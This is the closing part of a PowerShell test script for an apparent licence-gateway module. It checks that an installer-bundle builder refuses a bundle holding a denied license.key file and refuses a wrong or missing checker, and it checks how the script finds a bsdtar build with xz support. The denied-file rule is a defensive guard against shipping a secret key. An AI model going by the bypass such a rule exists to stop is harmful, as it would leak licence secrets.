    Check 'bundle: every entry is in the bundle folder' (@($bundleEntries.Keys | Where-Object { $_ -ne $bundleName -and -not $_.StartsWith("$bundleName/") }).Count -eq 0)
    $windowsChecker = Join-Path $bundleIn 'KeysGateway.LicenseCheck.exe'
    [System.IO.File]::WriteAllBytes($windowsChecker, [byte[]] @(0x4D, 0x5A, 0x90, 0))
    $message = try { New-KgInstallerBundle -Name $bundleName -Packages $bundlePackages -LicenseCheck $windowsChecker -PackagesDir $bundleOut -WorkDir $work | Out-Null; '' } catch { $_.Exception.Message }
    Check 'bundle: a checker that is not a Linux executable is refused' ($message -match 'not a Linux \(ELF\) executable') $message
    $message = try { New-KgInstallerBundle -Name $bundleName -Packages $bundlePackages -LicenseCheck (Join-Path $bundleIn 'missing') -PackagesDir $bundleOut -WorkDir $work | Out-Null; '' } catch { $_.Exception.Message }
    Check 'bundle: a missing checker is refused' ($message -match 'needs the licence checker') $message
    $deniedPackage = Join-Path $bundleIn 'license.key'
    New-File $deniedPackage "x`n"
    $message = try { New-KgInstallerBundle -Name $bundleName -Packages @($bundlePackages[0], $deniedPackage) -LicenseCheck $fakeChecker -PackagesDir $bundleOut -WorkDir $work | Out-Null; '' } catch { $_.Exception.Message }
    Check 'bundle: a denied file in the bundle fails it' ($message -match 'contains the denied file .*license\.key') $message

    # bsdtar without xz support (tar.exe of older Windows versions) is refused with what is missing and where to get it.
    $fakeDir = Join-Path $work 'fake-tar'
    New-Item -ItemType Directory -Path $fakeDir | Out-Null
    $fakeVersions = [ordered]@{ 'old' = 'bsdtar 3.5.2 - libarchive 3.5.2 zlib/1.2.5.f-ipp bz2lib/1.0.6'; 'gnu' = 'tar (GNU tar) 1.35' }
    $fakes = @{}
    foreach ($key in $fakeVersions.Keys) {
        if ($IsWindows) {
            $fakes[$key] = Join-Path $fakeDir "$key-tar.cmd"
            Set-Content -LiteralPath $fakes[$key] -Encoding ascii -Value "@echo $($fakeVersions[$key])"
        }
        else {
            $fakes[$key] = Join-Path $fakeDir "$key-tar"
            Set-Content -LiteralPath $fakes[$key] -Value @('#!/bin/sh', "echo '$($fakeVersions[$key])'")
            & chmod 755 $fakes[$key]
        }
    }
    $message = try { Get-KgBsdTar -Candidates @($fakes['old'], $fakes['gnu']) | Out-Null; '' } catch { $_.Exception.Message }
    Check 'bsdtar without liblzma is refused, saying that xz support is missing' ($message -match 'without xz support' -and $message -match '3\.5\.2') $message
    Check 'a tar that is not bsdtar is refused as such' ($message -match 'not bsdtar') $message
    Check 'the refusal says where to get bsdtar with xz support' ($message -match 'MSYS2' -and $message -match 'libarchive-tools') $message
    Check 'bsdtar with liblzma is accepted' ((Get-KgBsdTar -Candidates @($fakes['old'], $tar)) -eq $tar)

    # KEYSGATEWAY_BSDTAR names bsdtar by its full path (so that a folder such as MSYS2's usr\bin, with gpg, ssh and scp
    # in it, need not be on PATH); then no other bsdtar is tried.
    $savedBsdTar = $env:KEYSGATEWAY_BSDTAR
    try {
        $env:KEYSGATEWAY_BSDTAR = $tar
        Check 'KEYSGATEWAY_BSDTAR: the named bsdtar is used' ((Get-KgBsdTar) -eq $tar)
        $env:KEYSGATEWAY_BSDTAR = $fakes['old']
        $message = try { Get-KgBsdTar | Out-Null; '' } catch { $_.Exception.Message }
        Check 'KEYSGATEWAY_BSDTAR: a named bsdtar without xz support is refused, not replaced by another' ($message -match 'without xz support' -and
            $message -match [regex]::Escape($fakes['old']) -and $message -notmatch [regex]::Escape($tar)) $message
        $env:KEYSGATEWAY_BSDTAR = Join-Path $fakeDir 'missing-bsdtar'
        $message = try { Get-KgBsdTar | Out-Null; '' } catch { $_.Exception.Message }
        Check 'KEYSGATEWAY_BSDTAR: a missing file is an error' ($message -match 'KEYSGATEWAY_BSDTAR names' -and $message -match 'does not exist') $message
        $env:KEYSGATEWAY_BSDTAR = 'bsdtar'
        $message = try { Get-KgBsdTar | Out-Null; '' } catch { $_.Exception.Message }
        Check 'KEYSGATEWAY_BSDTAR: a name without a path is refused' ($message -match 'full path') $message
        Check 'the refusal recommends KEYSGATEWAY_BSDTAR' ($(try { Get-KgBsdTar -Candidates @($fakes['old']) | Out-Null; '' } catch { $_.Exception.Message }) -match 'KEYSGATEWAY_BSDTAR')
    }
    finally { $env:KEYSGATEWAY_BSDTAR = $savedBsdTar }
}
finally {
    Remove-Item -LiteralPath $work -Recurse -Force -ErrorAction SilentlyContinue
}

if ($script:failures.Count -gt 0) {
    Write-Host "PayloadCheck.psm1 tests FAILED: $($script:failures -join '; ')"
    exit 1
}
Write-Host 'PayloadCheck.psm1 tests passed.'
exit 0
